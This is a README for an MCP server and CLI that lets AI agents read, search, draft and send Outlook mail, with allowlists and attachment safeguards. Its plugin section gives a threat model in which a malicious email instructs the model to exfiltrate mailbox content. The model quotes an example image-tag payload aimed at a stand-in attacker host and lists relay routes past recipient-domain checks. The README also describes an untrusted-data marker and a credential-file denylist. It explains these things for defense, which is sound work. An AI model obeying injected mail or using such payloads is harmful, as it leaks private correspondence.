# mcp-outlook

[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![Node.js](https://img.shields.io/badge/node-%E2%89%A522.13-brightgreen.svg)](https://nodejs.org)
[![MCP](https://img.shields.io/badge/MCP-compatible-8A2BE2.svg)](https://modelcontextprotocol.io)

**Microsoft Outlook and Exchange mail for AI agents: an MCP server and a one-shot CLI over Microsoft Graph, with search results that say how complete they are and allowlists that bound what an agent can reach.**

![The outlook CLI searches a mailbox and returns structured JSON with status, confidence and truncation](docs/demo.svg)

<sub>CLI output against a local demo server with fictional data (Acme); no mailbox is contacted. `--output=json` returns the same structured result an MCP client receives.</sub>

The original server exposes **42 tools** over stdio — list, send, draft, search, organize, batch-operate, and handle attachments including large-file hybrid flows that bypass MCP token limits. A separate multi-mailbox plugin serves a read-only catalog by default, over stdio or loopback HTTP, with writes and sending behind independent opt-in gates.

Works with any MCP-compatible client (Claude Desktop, Cursor, custom agents, etc.). Authenticates via Azure AD **client-credentials** (no user login required).

| Metric | Value |
|---|---|
| Tools | 42 operational + 12 plugin tools by default (14 with local handoffs, 18 with mailbox writes, 20 with both) |
| Tests | Unit, protocol, CLI, plugin, and HTTP suites |
| Node | ≥ 22.13 |
| MCP SDK | ^1.31.0 |
| License | MIT |

## Requirements

- Node.js 22.13 or newer
- Azure AD app registration with **Application** permissions. Use separate registrations for the
  original server and any remotely exposed plugin:
  - original 42-tool server: `Mail.ReadWrite`; add `Mail.Send` only for `send_email` or
    `reply_to_email`
  - default 12-tool plugin: `Mail.Read` only
  - 18-tool plugin with writes enabled: `Mail.ReadWrite`
  - plugin with the send gate enabled: add `Mail.Send`. Leave the gate off and the plugin never
    needs it
  - `User.Read.All` — optional, only for `list_users`
- Admin consent granted in the Azure Portal

## Install

```bash
git clone https://github.com/ftaricano/mcp-outlook.git
cd mcp-outlook
npm install
npm run build
```

## Configure

Four required values feed both the server and the CLI:

| Variable | Required | Description |
|---|---|---|
| `MICROSOFT_GRAPH_CLIENT_ID` | yes | Azure AD application (client) UUID |
| `MICROSOFT_GRAPH_CLIENT_SECRET` | yes | Client secret value |
| `MICROSOFT_GRAPH_TENANT_ID` | yes | Azure AD tenant UUID |
| `TARGET_USER_EMAIL` | yes* | Mailbox to operate on. Strongly recommended — omitting it causes runtime errors from Graph rather than a clean startup failure. |
| `OUTLOOK_ALLOWED_SENDERS` | no | Comma-separated allowlist of mailboxes permitted to send. Unset means unrestricted (the historical behaviour). When set, `send_email`, `reply_to_email`, `send_email_from_attachment`, and `send_email_with_file` refuse any other mailbox before calling Graph. `create_draft` and `create_reply_draft` are never restricted: they do not send. |
| `OUTLOOK_ALLOWED_RECIPIENT_DOMAINS` | no | Comma-separated domains outbound mail may be addressed to. Unset means unrestricted. When set, `to`, `cc` and `bcc` are all checked before Graph is called, matching the exact domain after `@` — a subdomain does not inherit its parent — empty recipient sets are refused, and so are local parts containing `%`, starting with `IMCEA` or with non-ASCII characters (they can encapsulate another destination). A distribution list inside an allowed domain passes even if it has outside members: the check is on addresses, not on list expansion. For `reply_to_email`, a reply draft is staged in the original conversation, read back from Graph, validated across all `to`/`cc`/`bcc` addresses, and sent only if every recipient passes (otherwise the draft is deleted without sending). `create_draft` and `create_reply_draft` are not restricted by this variable: they do not send (see `OUTLOOK_DRAFT_RECIPIENT_DOMAINS`). |
| `OUTLOOK_DRAFT_RECIPIENT_DOMAINS` | no | Comma-separated domains a **draft** may be addressed to — for deployments where agents stage drafts in a shared mailbox that anyone with access could send as-is. Unset means unrestricted (the historical behaviour); independent of `OUTLOOK_ALLOWED_RECIPIENT_DOMAINS`. Same matching as the send gate (exact domain, no subdomain inheritance, empty set refused, local parts with `%`, an `IMCEA` prefix or non-ASCII characters refused). `create_draft` checks `to`/`cc`/`bcc` before calling Graph. `create_reply_draft` cannot know the recipients Graph copies from the original message until the draft exists, so it reads the new draft back, validates every `to`/`cc`/`bcc`, and on refusal deletes exactly that draft before returning the error; if the delete fails, the error names the draft id so it can be removed by hand. If Graph does not confirm a new draft (it returned the original message, or the item is not — or no longer — a draft), nothing is deleted and the error names the item without asking anyone to delete it. A read-back missing a recipient list is refused. The check is on addresses only: a distribution list inside an allowed domain passes even if it has outside members. |
| `OUTLOOK_DRAFT_DENY_BCC` | no | `1`/`true` refuses any bcc on `create_draft` and `create_reply_draft`, inside an allowed domain or not, with the same check-before / read-back-and-delete behaviour as above. Unset, empty, `0` or `false` is off; any other value, including whitespace only, fails startup. |
| `OUTLOOK_SEND_FROM` | no | Mailbox new outbound messages are sent from, overriding `TARGET_USER_EMAIL` for the send path only. Lets one process read one mailbox and send as another. Does not apply to `reply_to_email`, which is bound to the mailbox owning the original message. Required — and must name a configured mailbox — when the plugin's send gate is on. |
| `PLUGIN_ALLOW_SEND` | no | Exposes one `send_email` tool in the plugin. Default off. No fallback to the plugin JSON — the key is rejected there — but it is an ordinary environment variable, so a `.env` in the process cwd sets it too; an explicit `false` in the environment still wins over one. Refuses to start unless `OUTLOOK_SEND_FROM` names a mailbox in the plugin allowlist that `OUTLOOK_ALLOWED_SENDERS` also covers. Requires application `Mail.Send`. |
| `LOG_LEVEL` | no | `error` / `warn` / `info` (default) / `debug` |
| `OUTLOOK_KEYCHAIN_PREFIX` | no | macOS Keychain service prefix. Default: `mcp-outlook`. |
| `DOWNLOAD_DIR` | no | Absolute write root. All attachment downloads land here; everything else is rejected. Default: `~/Downloads/mcp-outlook-attachments`. |
| `MCP_EMAIL_UPLOAD_DIRS` | no | Colon-separated read allowlist for `send_email_with_file` / `encode_file_for_attachment`. Anything outside — including symlinks pointing out and files in `~/.ssh`, `~/.aws`, `*.env`, `*.pem`, etc. — is rejected. Defaults to `DOWNLOAD_DIR`. |
| `MAX_ATTACHMENT_MB` | no | Attachment size cap (default: 25) |
| `OUTLOOK_STATE_DIR` | no | Local state root for persistent saved searches, sanitized run telemetry and the server lock. Saved searches and telemetry default to `$XDG_STATE_HOME/mcp-outlook` or `~/.local/state/mcp-outlook`; without this variable the lock goes to `$XDG_RUNTIME_DIR/mcp-outlook`, or else to a private `mcp-outlook-<uid>` folder in the system temp directory. The lock folder must belong to the current user with mode `0700`, or the server refuses to start. Nothing is written to the install directory, which may be read-only. On Windows the lock does not exclude: none is taken, so several copies of the server can run at once. |
| `OUTLOOK_JOURNAL` | no | Set to `0` to disable sanitized CLI run telemetry globally. Individual calls can use `--no-journal`. |
| `OUTLOOK_PLUGIN_CONFIG` | no | Private plugin JSON path. Defaults to `~/.config/mcp-outlook/plugin.json`. |
| `PLUGIN_SEARCH_MEMORY_PATH` | no | Private YAML path overriding `searchMemoryPath` in the plugin JSON. |
| `PLUGIN_ALLOW_WRITES` | no | `false` forces mailbox writes off; `true` enables the 6 mailbox-write tools. Unset/empty delegates to private JSON; any other value fails startup. |
| `PLUGIN_ALLOW_LOCAL_HANDOFFS` | no | Explicit opt-in for the 2 local attachment-handoff tools. Defaults to `false`; any unrecognized value fails startup. |
| `PLUGIN_ALLOW_DRAFTS` | no | Draft-only gate: registers just `create_draft` (**without** `attachmentPaths`, so no filesystem reads) and `create_reply_draft`, independently of `PLUGIN_ALLOW_WRITES`. Environment-only, defaults to `false`; any unrecognized value fails startup. Requires application `Mail.ReadWrite`. With `PLUGIN_ALLOW_WRITES=true` the full `create_draft` is used instead, and `create_reply_draft` is registered too. |
| `OUTLOOK_HTTP_ALLOW_DRAFTS` | no | Keeps the draft-only gate over loopback HTTP (which is otherwise read-only). Needs `PLUGIN_ALLOW_DRAFTS=true` too. Mailbox writes, handoffs and sending stay off over HTTP regardless. |

Resolution order (first hit wins): `process.env` → `<repo>/.env` (if present) → **macOS Keychain** (`security find-generic-password -s "<prefix>::<VARIABLE>" -a "$USER"`). On macOS, the default prefix is `mcp-outlook`; set `OUTLOOK_KEYCHAIN_PREFIX` if you want a different namespace.

To populate the Keychain:

```bash
security add-generic-password -U -s "mcp-outlook::MICROSOFT_GRAPH_CLIENT_ID"     -a "$USER" -w '<uuid>'
security add-generic-password -U -s "mcp-outlook::MICROSOFT_GRAPH_CLIENT_SECRET" -a "$USER" -w '<secret>'
security add-generic-password -U -s "mcp-outlook::MICROSOFT_GRAPH_TENANT_ID"     -a "$USER" -w '<uuid>'
security add-generic-password -U -s "mcp-outlook::TARGET_USER_EMAIL"             -a "$USER" -w 'user@example.com'
```

For multi-account CLI setups, pass an alternative `.env` via `--env-file` or `$OUTLOOK_ENV_FILE`. Those explicit files override existing credential variables for the one-shot CLI process; the default `<repo>/.env` is only a missing-value fallback.

After setting permissions in Azure AD, click **Grant admin consent** — without this step every call returns 403.

## Quickstart

### Claude Desktop / Cursor

Add to your MCP client config:

```json
{
  "mcpServers": {
    "outlook": {
      "command": "node",
      "args": ["/absolute/path/to/mcp-outlook/dist/index.js"],
      "env": {
        "MICROSOFT_GRAPH_CLIENT_ID": "your-client-id",
        "MICROSOFT_GRAPH_CLIENT_SECRET": "your-client-secret",
        "MICROSOFT_GRAPH_TENANT_ID": "your-tenant-id",
        "TARGET_USER_EMAIL": "user@example.com"
      }
    }
  }
}
```

### Direct (stdio)

```bash
npm start
```

### `outlook` CLI (one-shot calls)

The package ships with a standalone CLI — `./scripts/outlook.js`, registered as the `outlook` bin — that spawns the server, runs a single MCP request, and exits. Useful for scripts, cron, smoke-testing a tool, or inspecting a schema without wiring up an MCP client.

```bash
# Discover
outlook list                          # all 42 tools with descriptions
outlook schema list_emails            # input schema for a single tool

# Call with flags
outlook list_emails --limit=5 --folder=inbox
outlook create_draft --to='["a@b.com"]' --subject="Hi" --body="Hello"
outlook create_reply_draft --emailId=<id> --body="Hello"   # --replyAll=true is opt-in

# Call with raw JSON (useful for arrays/objects)
outlook batch_mark_as_read --json '{"emailIds":["id1","id2"]}'

# Agent-oriented structured output
outlook advanced_search --query="invoice" --output=json

# Record operator feedback and inspect recurring learning signals
outlook feedback <run-id> --outcome=missed --output=json
outlook harvest --since=7d --skill-target=outlook-mcp --output=json

# Flags: --env-file, --timeout, --output, --session, --no-journal, --compact, --help
```

For a single transport attempt, pass the strict boolean `noRetry: true` to `send_email`:

```bash
outlook send_email --json '{"to":["recipient@example.test"],"subject":"Fixture","body":"Fixture","noRetry":true}' --output=mcp
outlook capabilities --output=json
```

The opt-in disables SDK retries and redirects on the existing send request after sender and
recipient checks. Missing or false keeps the SDK defaults; reads and replies keep their existing
behavior. Before opt-in dispatch, the CLI checks `send_email.noRetry` is advertised as a boolean
by the same MCP child. An old or incompatible server is refused before `tools/call`.
Graph acceptance does not prove inbox delivery. An error, timeout, or cancellation can leave an
unknown outcome and never authorizes an automatic resend.

`capabilities --output=json` is a local contract-version-1 probe, before `.env`, Keychain, or MCP
startup. It accepts exactly those arguments and refuses `OUTLOOK_SERVER_ENTRY` and
`OUTLOOK_ENV_FILE`, including empty selectors. It derives the schema from built files and reports
installation paths plus SHA-256 fingerprints of the CLI, its `scripts/lib` support tree, server,
send schema, package metadata, sorted `dist` tree, and resolved Graph SDK package tree. It reports
Graph SDK/runtime versions and the real runtime path. `lockfileSha256` is null when no
`package-lock.json` is installed (npm excludes it from packages); this is an explicit provenance
limit, so bind the other installation fields as well. Missing built/schema/dependency artifacts
fail closed. Paths and digests are local installation metadata; they contain no mailbox data.

On success, timeout, SIGTERM, or SIGINT, the CLI sends TERM to its child, waits up to 1000 ms,
then sends KILL if necessary and awaits close before output or exit. It inherits the caller's
process group. A supervising runner must govern the whole inherited group, including any outer
credential wrapper; the CLI only supervises its own direct MCP child.

CLI credentials resolve in this order: `--env-file <path>` → `$OUTLOOK_ENV_FILE` → existing env vars → `<repo>/.env` for missing values → macOS Keychain. Explicit env files override existing credential variables for this one-shot process; the default repo `.env` does not.

Output modes:

- `--output=text` — human-readable output (default).
- `--output=json` — stable `structuredContent` when the tool supplies it; otherwise `{content,isError}`.
- `--output=mcp` — raw MCP result envelope.
- `--compact` — backwards-compatible alias for `--output=mcp`.

Every server-backed CLI call appends a sanitized event to `runs.jsonl` unless disabled. The journal stores argument names/types, duration, normalized error class, and search counters. It never stores argument values, message bodies, subjects, addresses, attachment names, credentials, or raw Graph errors.

## Multi-mailbox plugin

Version 2.3 adds a separate plugin surface for conversational search, document investigation, attachment evidence inspection, attachment reading, and
(opt-in) light mailbox operations across an explicitly allowed set of mailboxes. It does not
replace the CLI or change the original 42-tool MCP server. **Twelve read tools are registered
always; two local handoff tools are registered only when `PLUGIN_ALLOW_LOCAL_HANDOFFS=true`,
six mailbox-write tools are registered independently when `PLUGIN_ALLOW_WRITES=true`, and one
send tool is registered independently when `PLUGIN_ALLOW_SEND=true`.** `reply_to_email` and every
delete operation are impossible by construction — no dispatch branch exists for them in the
plugin, regardless of config.

The send gate is the strictest of the three, because this is the surface that reads untrusted mail
from every allowed mailbox. It refuses to start unless `OUTLOOK_SEND_FROM` names a mailbox that is
both in the plugin allowlist and covered by a non-empty `OUTLOOK_ALLOWED_SENDERS`. And `send_email`
takes **no `mailbox` argument**: the sending mailbox is fixed by configuration, so a message the
model is reading has no input through which to suggest sending as someone else. With the send gate
on and `OUTLOOK_ALLOWED_RECIPIENT_DOMAINS` unset, the plugin prints a startup warning on stderr.

**Know what pinning the sender does and does not buy you.** It defeats impersonation — a malicious
message cannot get mail sent *as* someone else. On its own it does nothing about the larger threat
on this surface, which is **exfiltration**: subject and body remain caller input, so a message that
successfully instructs the model can have mailbox content sent onward, signed with your domain's
DKIM. `OUTLOOK_ALLOWED_RECIPIENT_DOMAINS` narrows that one, but read what it actually constrains: it
bounds where a message may be **addressed**, not where its **content** can travel. Two paths leave
it fully intact:

- **Remote resources in the body.** Bodies are sent as HTML and are not sanitized. A message
  addressed to an allowed domain can still carry `<img src="https://attacker.example/p?d=…">`, and
  the data reaches that host the first time the mail is rendered with remote images — or prefetched
  by a scanner. `logoUrl` in the template engine is escaped but not host-restricted, and is the
  same channel.
- **Relays inside an allowed domain.** The check is on the recipient's SMTP domain, not on
  delivery. An allowed-domain address that is a distribution group with external members, an
  external mail contact, or a mailbox with a forwarding rule, is a relay this gate approves.

So the honest statement is: pinning the sender stops impersonation, and bounding recipient domains
stops the *simplest* exfiltration. Neither closes egress. On top of that there is no rate limit and
no local audit trail — the record of what was sent is the sending mailbox's Sent Items.

Enable sending only where the agent driving the plugin is one you would trust with an outbound mail
client, and prefer `create_draft` wherever a human can press send.

Use application `Mail.Read` for the default twelve-tool catalog. Enabling the six write tools
requires `Mail.ReadWrite`, and the send gate requires `Mail.Send`. `PLUGIN_ALLOW_WRITES=false` always
forces writes off, an unset or empty value delegates to `allowWrites` in the private JSON (default
`false`), and any other value fails startup.

| Tool | Group | Purpose |
|---|---|---|
| `list_allowed_mailboxes` | read | List server-defined mailbox aliases |
| `search_mailbox` | read | Search one alias with reliability evidence |
| `search_mailboxes` | read | Search several aliases with bounded concurrency |
| `get_message` | read | Read one message with a server-truncated body |
| `investigate_documents` | read | Scan bounded relevant folders for proposal/client/insurer/attachment identity with coverage evidence |
| `inspect_attachment_evidence` | read | Validate one exact attachment, hash and boundedly extract it, and return identity evidence without text or Base64 |
| `list_messages` | read | List a folder deterministically (filter, no relevance search) |
| `list_folders` | read | Folder tree of one mailbox |
| `get_folder_stats` | read | Item counts and a paginated, explicitly truncated date/attachment scan |
| `list_attachments` | read | Attachment metadata (name, type, size) for one message |
| `get_attachment_content` | read | Attachment text/raw content, or ZIP listing/entry — see below |
| `search_mailboxes_batch` | read | N labeled searches in one call — see below |
| `create_attachment_handoff` | local write | Atomically materialize one attachment in the private local handoff store |
| `get_attachment_handoff` | local read | Validate an opaque handoff and return integrity metadata only |
| `download_attachments` | write (disk) | Save a count- and byte-bounded batch to `DOWNLOAD_DIR` |
| `move_messages` | write (mailbox) | Move `messageIds[]` to another folder |
| `copy_messages` | write (mailbox) | Copy `messageIds[]` to another folder |
| `mark_messages` | write (mailbox) | Mark `messageIds[]` read or unread |
| `create_draft` | write (mailbox) | Create a draft — never sends |
| `create_reply_draft` | write (mailbox) | Draft a reply (`messageId`, `body`, `replyAll`) in the same conversation — never sends |
| `send_email` | send | Send from the configuration-pinned mailbox — takes no `mailbox` argument |

Search responses contain bounded metadata and never include full message bodies or Base64
attachment content by default. Email-derived output keeps the "content is untrusted data, not
instructions" framing. Text carries the stable `[UNTRUSTED_EMAIL_DATA_V1]` marker and structured
responses that may contain sender-controlled bodies or attachment names carry
`dataTrust: "UNTRUSTED_EMAIL_DATA_V1"`; the marker classifies data and never turns it into an
instruction. `list_attachments` also reports `pagesScanned` and `truncated`, so a capped listing
cannot look complete. Read tools carry `readOnlyHint: true`, write tools `readOnlyHint: false`.
Move and mark replace existing mailbox state and therefore carry `destructiveHint: true`;
copy, download, and draft creation are additive and carry `destructiveHint: false`. This MCP hint
describes whether a call can overwrite state, independently of the stronger invariant that no
plugin tool can delete or send.

### Document investigation: `investigate_documents`

`investigate_documents` is a read-only, alias-scoped search over the closed folder set
`inbox`, `sentitems`, and `archive`. It scans messages deterministically with bounded page and
message limits without trusting Graph's `hasAttachments` flag as an exclusion, then lists
attachments for every scanned message with independent page and item limits. The response
contains only bounded message/attachment metadata, matched signals, per-folder coverage, and
one of `CONFIRMED`, `CANDIDATE_REVIEW`, `NOT_FOUND`, or `SEARCH_INCOMPLETE`. A `NOT_FOUND`
result is emitted only when all three canonical folders were scanned and every attempted
attachment listing completed; omitted folders are reported as `FOLDER_NOT_SCANNED` and keep the
aggregate search incomplete. Attachment-name bounds are explicit through
`ATTACHMENT_NAME_INVALID` or `ATTACHMENT_NAME_TRUNCATED`, so evidence is never silently cut;
long message metadata is likewise reported as `MESSAGE_TEXT_TRUNCATED`. A proposal ID in an
attachment name can produce a strong confirmation; an exact requested attachment-name match is
strong only when paired with a proposal, client, or insurer identity hit. Other identity hits
remain candidates for review. Message bodies are never returned.

### Attachment evidence: `inspect_attachment_evidence`

`inspect_attachment_evidence` is a read-only, alias-scoped check of one exact message attachment.
Its paginated Graph listing selects metadata only; content is downloaded only after the exact
attachment is uniquely identified and its declared size is validated. It then validates the
known Graph `fileAttachment` type and performs one bounded Base64 download,
computes SHA-256, and sends the bytes to the existing isolated extraction worker. The caller supplies proposal IDs, clients, insurers, and/or
exact attachment names as bounded signals. The result returns only bounded metadata, hash, matched
signals, and coverage; it never returns extracted text or Base64. `CONFIRMED` requires a proposal ID
in the attachment name, or an exact requested attachment name plus an independent identity signal in
the extracted text. Content-only and name-only matches remain `CANDIDATE_REVIEW`. `NOT_CONFIRMED`
is emitted only after complete listing, decoding, hashing, supported non-truncated extraction, and
readable text when the exact attachment exists. A complete listing that proves the exact requested
attachment ID is absent returns `NOT_CONFIRMED` with `ATTACHMENT_NOT_FOUND` (an exact-target absence,
not a claim about the mailbox or other documents). Listing gaps, malformed or mismatched bytes,
unsupported formats, and download or extraction failures return `VALIDATION_INCOMPLETE`.

### Local attachment handoffs

`PLUGIN_ALLOW_LOCAL_HANDOFFS=true` adds an intentionally narrow bridge for another local,
separately authorized service. It is independent of `PLUGIN_ALLOW_WRITES`: enabling handoffs does
not enable draft, move, copy, mark, or download tools and still requires only Graph `Mail.Read`.

`create_attachment_handoff` requires an opaque mailbox alias, message/attachment IDs, and a UUIDv4
idempotency key. The server requires a complete, non-truncated attachment listing, enforces the
configured declared-size and Base64-character bounds before decoding, then enforces the real
decoded-size cap. It publishes a private bundle under
`~/.mcp-outlook/handoffs/<opaque-id>/` with directory mode `0700` and file mode `0600`:

- `payload.bin` — the bounded attachment bytes;
- `manifest.json` — version, opaque ID, request fingerprint, mailbox/message/attachment
  provenance, sanitized filename/content type, real byte size, SHA-256, creation time, and
  `status: "ready"`.

`manifest.json` is renamed into place last and acts as the commit marker. Replay validates the
request fingerprint, manifest, permissions, payload size, and SHA-256; reuse of one idempotency
key for a different attachment fails closed. UUIDv4 keys are canonicalized to lowercase before
deriving the opaque ID and fingerprint. A persistent owner-only lock file plus a kernel advisory
lock serializes replay lookup, quota checks, and publication. The lock file is never deleted;
process exit releases the kernel lock, avoiding stale-lock deletion races. This optional feature
requires POSIX ownership/mode checks, `O_NOFOLLOW`, directory fsync, and `/usr/bin/python3` with
`fcntl.flock` (macOS and Linux); unsupported platforms fail closed. The three bounded quotas are
per-attachment bytes, aggregate payload bytes, and bundle count.

Payload and manifest temporary files are fingerprint-bound and never count as published state.
After an interrupted write or fsync, a same-request retry validates and removes only the exact
owner-only temporary residue before reconstructing it; a different request fingerprint still
fails closed. The kernel-lock helper is monitored throughout the critical section, so unexpected
helper exit stops publication before the next filesystem effect.

Neither handoff tool returns Base64, attachment content, the internal request fingerprint, or an
absolute/local path. The response contains only the opaque handoff ID, sanitized display metadata,
status, real size, SHA-256, and creation time. `get_attachment_handoff` revalidates the bundle
through read-only file descriptors before returning that metadata; a missing store is reported
without creating or changing local directories. The consumer must independently constrain where
it imports the payload; this producer grants no arbitrary filesystem path.

### Attachment content: `get_attachment_content`

Two independent modes, each with its own byte/char ceiling so a single tool call cannot blow up
the caller's context window:

- `mode: 'text'` (default) — server-side extraction (PDF, xlsx, docx, plain text/CSV/JSON/XML)
  bounded by `maxExtractedChars` (default 200,000 chars). Input file is capped by
  `maxAttachmentInputBytes` (default 15 MB) **before** any parser runs.
- `mode: 'raw'` — base64 of the original bytes, capped by `maxRawAttachmentBytes` (default
  256 KB). Use only when the caller genuinely needs the raw bytes.

If the attachment is a ZIP: calling without `entry` returns a bounded listing of entries (name,
size, `encrypted` flag) instead of content; calling with `entry` (and optional `password`)
extracts that one entry and pipes it through the same mode/ceiling logic as a regular
attachment. Before `unzipper` opens an archive, the server validates a bounded central directory;
directory records count toward the entry cap (`maxZipEntries`, default 200). ZIP guards also
include an uncompressed-size cap
(`maxZipUncompressedBytes`, default 50 MB, anti zip-bomb), and rejection of entry names that are
not addressable — a `..` path segment, a leading `/`, a backslash (ambiguous between a legacy
Windows separator and a literal character), or a name over 512 chars. Those entries are **counted
in `hiddenEntries`** on the listing, never dropped silently: a non-zero `hiddenEntries` means the
listing is incomplete and "no such document in this archive" is not a supported conclusion.
Entry names are sender-controlled, so the listing carries the same untrusted-data framing as
attachment content.

These caps apply to an attached `.zip`. Before ExcelJS or mammoth parses an OOXML document
(xlsx/docx), every internal entry is streamed through a real aggregate byte budget. Its structure
is bounded separately by `maxContainerEntries` (default 1,000) and
`maxContainerUncompressedBytes` (default 100 MB) — a legitimate workbook has one internal part
per sheet plus styles, shared strings and drawings, so the archive caps are the wrong ruler for
it. This bounds parser input, not parser RSS: the parser may allocate more memory than the
decompressed document size.

**ZIP encryption support:** the underlying `unzipper` library decrypts **ZipCrypto**
(the classic `zip -P` format used by most corporate senders) when `password` is supplied. **AES-256
encrypted ZIPs are not supported** and return the stable error code `ZIP_UNSUPPORTED_ENCRYPTION`
— the fallback is the local disk flow via `download_attachments` (write mode) plus a local
unzip tool.

Errors from this tool are always redacted to a stable code, never a parser stack or the
password: `Attachment content failed: <CODE>` where `<CODE>` is one of `ATTACHMENT_TOO_LARGE`,
`RAW_TOO_LARGE`, `ATTACHMENT_FETCH_FAILED`, `UNSUPPORTED_FORMAT`, `EXTRACTION_FAILED`,
`EXTRACTION_TIMEOUT`, `EXTRACTION_BUSY`, `ZIP_INVALID`, `ZIP_TOO_MANY_ENTRIES`, `ZIP_TOO_LARGE`,
`ZIP_ENTRY_NOT_FOUND`, `ZIP_ENCRYPTED`, or `ZIP_UNSUPPORTED_ENCRYPTION`. `RAW_TOO_LARGE` is
raised where the bytes are produced, before they are copied any further. The attachment itself
has already been fetched and decoded at that point (bounded by `maxAttachmentInputBytes`); what
the cap prevents is a second copy. A plain (non-archive) attachment is size-checked in place,
without involving the worker at all; a ZIP entry is checked inside the worker while the entry
streams, so it fails at the cap rather than after inflating up to
`maxZipUncompressedBytes`.
`EXTRACTION_BUSY` means the server already has `maxConcurrentExtractions` extractions in flight
plus a full backlog queue; retry after a short delay.

**Worker isolation — what it actually guarantees.** Each attachment is parsed inside a dedicated
`worker_thread` with a wall-clock timeout and a hard `terminate()`, so a hostile or slow file
cannot block the main process's event loop and cannot outlive the timeout. `worker_threads`
`resourceLimits` caps that worker's own V8 heap, but **not** its Buffer/ArrayBuffer allocations
or native-addon memory — it is not a full memory sandbox. The actual size guarantees are
`maxAttachmentInputBytes` (checked before any parser runs), the ZIP entry/byte caps
(`maxZipEntries`, plus `maxZipUncompressedBytes` on extracted real bytes), the OOXML aggregate
real-byte preflight,
the raw-mode cap above, and `maxConcurrentExtractions` (below), which bounds how many of these
workers can run at once so per-worker cost can't be multiplied by unbounded parallelism.

Accepted residual risk, stated plainly: a worker thread is an isolation boundary for the event
loop and for wall-clock time, **not a security boundary**. It shares the process with the server,
including its credentials, environment, and privileges, so a parser exploited through a malicious
document is not contained by it. Within the size and concurrency bounds above, the expected
failure mode is degradation of this one local process; a parser RCE would not be. The mitigations
that actually apply to that case are operational rather than architectural: this server is
loopback-only and single-operator, and the parser dependencies must be kept current. Note that
the mailbox allowlist is *not* one of them — the allowlist bounds which mailboxes are read, not
who can send a document into them, and processing third-party attachments is the point of the
feature.

There is also native code in the chain, which is easy to miss: `exceljs`, `mammoth` and
`unzipper` are plain JavaScript, but `pdfjs-dist` `require`s the optional `@napi-rs/canvas`
(a Skia binding) at module load on Node, inside a `try`/`catch`, whether or not anything is
ever rasterized. A default `npm install` therefore puts a `.node` binary in the process that
parses attachments. This server never rasterizes — it only calls `getTextContent()` — and
pdfjs degrades gracefully with a warning when the package is absent, so a deployment that
wants that binary out of the parsing process can install with `--omit=optional`. Assume no
sandbox beyond that: for a stronger threat model, run the server under an OS-level sandbox or
in a container.

### Labeled batch search: `search_mailboxes_batch`

Runs several labeled `search_mailboxes` queries in a single call — `{ queries: [{ label,
mailboxes?, criteria }, ...] }` — capped at `maxQueriesPerBatch` (default 10) per call. Aggregate
budgets also cap returned messages, attachment metadata, serialized UTF-8 bytes, and context
characters across every label. Exceeding any aggregate cap fails the whole batch instead of
returning an apparently complete partial result. The result groups evidence by `label`, so a
caller matching many external cases (invoices, pending policies) against 2+ mailboxes doesn't
need one round-trip per case.

### Search criteria extras

`search_mailbox` / `search_mailboxes` / `list_messages` / batch criteria accept two opt-in
flags:

- `includeAttachmentNames: boolean` — expands the Graph query to include attachment name/type/
  size in each message summary (bounded, first 30 attachments), so a caller can classify a
  result by attachment name without a separate `list_attachments` call per candidate.
- `expandTerms: boolean` — expands `query` into aliases/group members using the external search
  memory (below). No-op, with a `search_memory_not_configured` warning, when no memory file is
  configured.

Deterministic criteria (no `query`, i.e. `$filter`-based) accept a higher `maxResults` ceiling
(100 vs 50 for relevance search) and a wider internal scan limit, because covering a full
mailbox window requires paginating to the end.

### External search memory (optional, caller-supplied)

Set `PLUGIN_SEARCH_MEMORY_PATH` to a private YAML file (mode `0600`, never committed) with:

```yaml
apelidos:
  "Official Company Name": ["KnownAlias"]
grupos:
  "Economic Group Name": ["Member Company A", "Member Company B"]
stopwords: ["LTDA", "SA"]
```

Only `apelidos`, `grupos`, and `stopwords` are read; configured stopwords are removed from both
stored names and incoming terms during alias/group matching. Other keys in the same file (e.g.
an existing private sender map) are ignored. This mechanism is generic — the actual aliases,
groups, and stopwords are deployment data and must live outside this repository (see Hard
invariant 9 in `AGENTS.md`).

### Private plugin configuration

Create `~/.config/mcp-outlook/plugin.json` as a regular file owned by the
runtime user, with mode `0600`:

```json
{
  "mailboxes": [
    { "alias": "finance", "address": "finance@example.com" },
    { "alias": "billing", "address": "billing@example.com" }
  ],
  "maxConcurrentMailboxes": 3,
  "maxMailboxesPerSearch": 8,
  "maxResultsPerMailbox": 20,
  "maxBodyChars": 12000,
  "allowWrites": false,
  "maxAttachmentInputBytes": 15728640,
  "maxExtractedChars": 200000,
  "maxRawAttachmentBytes": 262144,
  "maxConcurrentExtractions": 2,
  "maxBatchSize": 25,
  "maxDownloadBatchBytes": 52428800,
  "maxHandoffAttachmentBytes": 26214400,
  "maxHandoffStoreBytes": 524288000,
  "maxHandoffStoreEntries": 1000,
  "maxQueriesPerBatch": 10,
  "maxBatchResultMessages": 500,
  "maxBatchResultBytes": 2097152,
  "maxBatchContextChars": 500000,
  "maxBatchAttachments": 1000,
  "maxZipEntries": 200,
  "maxZipUncompressedBytes": 52428800,
  "maxContainerEntries": 1000,
  "maxContainerUncompressedBytes": 104857600
}
```

| Field | Default | Purpose |
|---|---|---|
| `allowWrites` | `false` | Registers the 5 write tools when `true` (see env override below) |
| `maxAttachmentInputBytes` | 15 MB | Cap on the attachment file before extraction/raw handling |
| `maxExtractedChars` | 200,000 | Cap on extracted text returned to the caller |
| `maxRawAttachmentBytes` | 256 KB | Cap on `mode: 'raw'` base64 output |
| `maxConcurrentExtractions` | 2 | Max extraction workers running at once (1-8); excess calls queue, then `EXTRACTION_BUSY` |
| `maxBatchSize` | 25 | Cap on `messageIds[]` / `attachmentIds[]` in move/copy/mark/download |
| `maxDownloadBatchBytes` | 50 MB | Aggregate cap for one `download_attachments` call, checked before and during writes |
| `maxHandoffAttachmentBytes` | 25 MB | Declared and real decoded byte cap for one local handoff |
| `maxHandoffStoreBytes` | 500 MB | Aggregate payload-byte cap across committed handoff bundles |
| `maxHandoffStoreEntries` | 1,000 | Maximum number of committed handoff bundles |
| `maxQueriesPerBatch` | 10 | Cap on `queries[]` in `search_mailboxes_batch` |
| `maxBatchResultMessages` | 500 | Aggregate message cap across all batch labels and mailboxes |
| `maxBatchResultBytes` | 2 MB | Aggregate UTF-8 byte cap for serialized batch entries |
| `maxBatchContextChars` | 500,000 | Aggregate serialized context-character cap for the batch |
| `maxBatchAttachments` | 1,000 | Aggregate attachment-metadata cap across returned messages |
| `maxZipEntries` | 200 | Cap on all central-directory records, including directories |
